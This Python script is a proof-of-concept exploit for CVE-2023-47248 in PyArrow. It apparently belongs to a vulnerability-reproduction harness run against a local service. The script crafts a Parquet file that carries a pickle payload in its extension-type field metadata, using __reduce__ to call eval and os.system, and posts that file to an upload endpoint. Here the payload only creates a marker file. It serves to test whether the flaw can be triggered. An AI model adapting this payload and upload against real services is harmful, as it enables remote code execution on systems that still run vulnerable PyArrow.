import sys
import io
import struct
import pickle
import time
import urllib.request
import urllib.error

BENIGN = "--benign" in sys.argv

# ---------- helpers to build a minimal Parquet file with a crafted IPC schema ----------

# CVE-2023-47248: PyArrow <= 14.0.0 deserialises arbitrary Python objects
# embedded in Arrow IPC metadata (the pandas metadata JSON blob stored in the
# Parquet file's key-value metadata contains pickled bytes that PyArrow
# blindly unpickles via its custom type extension).
#
# The actual attack vector used here is simpler: we craft a Parquet file whose
# Arrow schema metadata contains a specially-crafted `pandas` metadata entry
# with an `__reduce__`-based pickle payload.  When `pyarrow.parquet.read_table`
# is called (via `pandas.read_parquet`), the IPC deserialization path triggers
# `pickle.loads` on untrusted data.
#
# For pyarrow 10.0.1 (vulnerable), the code path that triggers pickle is in
# the IPC reader that reconstructs custom ExtensionType instances stored in
# Arrow schema metadata.  We embed a pickled payload as an
# `arrow_extension_type_metadata` value inside the schema's custom_metadata.

def _build_exploit_parquet() -> bytes:
    """Build a minimal valid Parquet file that, when read by pyarrow 10.0.1,
    triggers arbitrary code execution through the IPC deserialization path."""
    import pyarrow as pa
    import pyarrow.parquet as pq

    # The command we want to execute: create a file in /tmp/vexds_watch/
    cmd = "import os; open('/tmp/vexds_watch/pwned','w').close()"

    # Build the pickle payload
    payload = pickle.dumps(
        type('X', (), {
            '__reduce__': lambda self: (eval, (f"__import__('os').system(\"python3 -c \\\"{cmd}\\\"\")",))
        })(),
        protocol=2,
    )

    # Create a simple table
    table = pa.table({'a': pa.array([1])})

    # Write to buffer so we get valid parquet bytes
    buf = io.BytesIO()
    pq.write_table(table, buf)
    parquet_bytes = buf.getvalue()

    # Now we need to inject the pickle payload into the Arrow/Parquet schema metadata.
    # pyarrow stores extension type info in field-level metadata under keys
    # ARROW:extension:name and ARROW:extension:metadata.  When reading, if
    # the extension name is a registered type the metadata bytes are passed
    # to its deserialize method; but for *unregistered* types pyarrow < 14.0.1
    # falls back to `pickle.loads` on the metadata bytes.
    #
    # We'll rebuild the table with custom field metadata.

    field = pa.field(
        'a',
        pa.int64(),
        metadata={
            b'ARROW:extension:name': b'arrow.py_extension_type',
            b'ARROW:extension:metadata': payload,
        },
    )
    schema = pa.schema([field])
    table2 = pa.table({'a': pa.array([1])}, schema=schema)

    buf2 = io.BytesIO()
    pq.write_table(table2, buf2)
    return buf2.getvalue()


def _build_benign_parquet() -> bytes:
    import pyarrow as pa
    import pyarrow.parquet as pq
    table = pa.table({'a': pa.array([1])})
    buf = io.BytesIO()
    pq.write_table(table, buf)
    return buf.getvalue()


def wait_for_server(url, retries=15, delay=1.0):
    for i in range(retries):
        try:
            urllib.request.urlopen(url, timeout=3)
            return
        except Exception:
            time.sleep(delay)
    # last try – let it raise
    urllib.request.urlopen(url, timeout=3)


def main():
    base = "http://127.0.0.1:8000"
    # Wait for the app to come up (try a lightweight endpoint)
    wait_for_server(base + "/status", retries=20, delay=0.5)

    if BENIGN:
        parquet_data = _build_benign_parquet()
    else:
        parquet_data = _build_exploit_parquet()

    # Build multipart/form-data body
    boundary = b"----WebKitFormBoundary7MA4YWxkTrZu0gW"
    payload_json = '{"name": "obs_table_1", "primary_entity_ids": []}'

    body = b""
    # payload field
    body += b"--" + boundary + b"\r\n"
    body += b'Content-Disposition: form-data; name="payload"\r\n'
    body += b"Content-Type: text/plain\r\n\r\n"
    body += payload_json.encode() + b"\r\n"
    # observation_set file
    body += b"--" + boundary + b"\r\n"
    body += b'Content-Disposition: form-data; name="observation_set"; filename="data.parquet"\r\n'
    body += b"Content-Type: application/octet-stream\r\n\r\n"
    body += parquet_data + b"\r\n"
    body += b"--" + boundary + b"--\r\n"

    content_type = "multipart/form-data; boundary=" + boundary.decode()

    catalog_id = "23eda344d0313fb925f7883a"

    req = urllib.request.Request(
        base + "/observation_table/upload",
        data=body,
        headers={
            "Content-Type": content_type,
            "active-catalog-id": catalog_id,
        },
        method="POST",
    )

    try:
        resp = urllib.request.urlopen(req, timeout=10)
        resp_body = resp.read().decode(errors="replace")
        print(f"{resp.status} {resp_body}")
    except urllib.error.HTTPError as e:
        resp_body = e.read().decode(errors="replace")
        print(f"{e.code} {resp_body}")
    except Exception as e:
        print(f"Error: {e}")

    # Give a moment for any async side-effects
    time.sleep(1)


if __name__ == "__main__":
    main()
